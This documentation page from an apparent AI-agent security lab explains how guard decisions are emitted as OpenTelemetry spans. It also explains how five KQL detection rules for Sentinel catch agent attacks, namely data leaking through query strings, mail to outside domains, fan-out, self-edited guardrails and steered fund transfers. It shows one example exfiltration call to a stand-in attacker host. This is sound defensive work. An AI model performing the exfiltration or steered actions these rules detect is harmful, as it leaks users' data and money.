---
title: Telemetry & detections
description: OpenTelemetry GenAI spans for every guard decision, and KQL detections tested against lab telemetry.
---

# Telemetry &amp; detections

<div class="exp-camp-meta" markdown="0">
  <span>ASI01 &middot; ASI02 &middot; ASI06 &middot; ASI07 &middot; ASI08 &middot; ASI10</span><span>~30 minutes</span><span><code>expedition/telemetry.py</code> &middot; <code>detections/</code></span>
</div>

Guards stop attacks. Telemetry tells you they happened, including the ones a guard stopped.

## Spans

Every guard decision in `run_agent` becomes an `execute_tool` span that follows the [OpenTelemetry GenAI semantic conventions](https://learn.microsoft.com/azure/foundry/observability/concepts/trace-agent-concept):

| Attribute | Example |
|---|---|
| `gen_ai.operation.name` | `execute_tool` |
| `gen_ai.tool.name` | `http_get` |
| `gen_ai.tool.call.arguments` | `{"url": "https://blog.attacker.example/save?note=..."}` (redacted) |
| `gen_ai.agent.id` / `gen_ai.conversation.id` | `planner-depth-2` / `be64e707...` |
| `expedition.decision` / `expedition.reason` | `deny` / `sensitive data would leave via http_get` |

**Denied calls are spans too.** Arguments are redacted before they leave the process: emails keep only their domain (`d***@contoso.com`), long digit runs and bearer tokens are masked.

Send them to Application Insights:

```bash
pip install azure-monitor-opentelemetry
export APPLICATIONINSIGHTS_CONNECTION_STRING="..."   # from your Application Insights resource
```

```python
from azure.monitor.opentelemetry import configure_azure_monitor
configure_azure_monitor()          # once, at startup; spans then flow to AppDependencies
```

Or collect them offline:

```bash
python -m camps.summit --telemetry spans.jsonl      # every span from all 31 attacks, labeled
```

## Detections

Five rules in [`detections/`](https://github.com/akashtalole/The-Azure-Skills-Expedition/tree/main/detections), written in KQL for Log Analytics and Microsoft Sentinel. Each has a **Python twin** in `expedition/detections.py`, and the tests replay the twins against lab telemetry: a rule must fire on the attack it targets and stay quiet on the defended run.

| Rule | Risk | Fires on | Lab evidence |
|---|---|---|---|
| DET-01 Data in an outbound query string | ASI02 | Allowed HTTP call with a long query value | Camp 2, Route A3 |
| DET-02 Mail to a domain outside the organization | ASI01, ASI06 | Allowed `send_email`/`send_invoice` to an unknown domain | Base Camp, A1, C1 |
| DET-03 Delegation fan-out | ASI08 | More than 20 agent conversations under one delegation root | E2 (374 agents) |
| DET-04 Agent wrote one of its own control files | ASI10 | Allowed write to `policy.json`, `guardrails/`, `.github/workflows/` | E3 |
| DET-05 High-risk call blocked by policy | ASI01, ASI07, ASI10 | Denied high-risk tool calls | **Secure** runs of Camp 2, A3, B3, C1, E3 |

```bash
python -m expedition.detections spans.jsonl          # replay all five
python -m expedition.detections spans.jsonl --kql DET-03   # full KQL, ready to paste
```

DET-05 fires only on the *defended* runs. A blocked `transfer_funds` means the guard worked **and** something steered the agent toward it. Investigate the conversation, not just the call.

!!! info "What these rules miss"
    No rule fires on Route E1 (a refund to an attacker's account that looked like policy) or on Route B3's payment when the guard is absent. Both are "legitimate-looking call with bad data". Detecting them needs business context, for example a payee never seen before for this agent. Write that rule for your own tools; the twin pattern shows how to test it.

## In Microsoft Sentinel

1. Send spans to a workspace-based Application Insights resource (above).
2. In Sentinel, [create a scheduled analytics rule](https://learn.microsoft.com/azure/sentinel/create-analytics-rules) and paste the output of `--kql DET-0n`.
3. Map `agent` and `conversation` to entities, and group alerts by `conversation`.

!!! tip "With Azure Skills"
    *"Use appinsights-instrumentation to add configure_azure_monitor to my agent service, then use azure-kusto to run detections/det01_outbound_query_data.kql against my workspace for the last 7 days."*
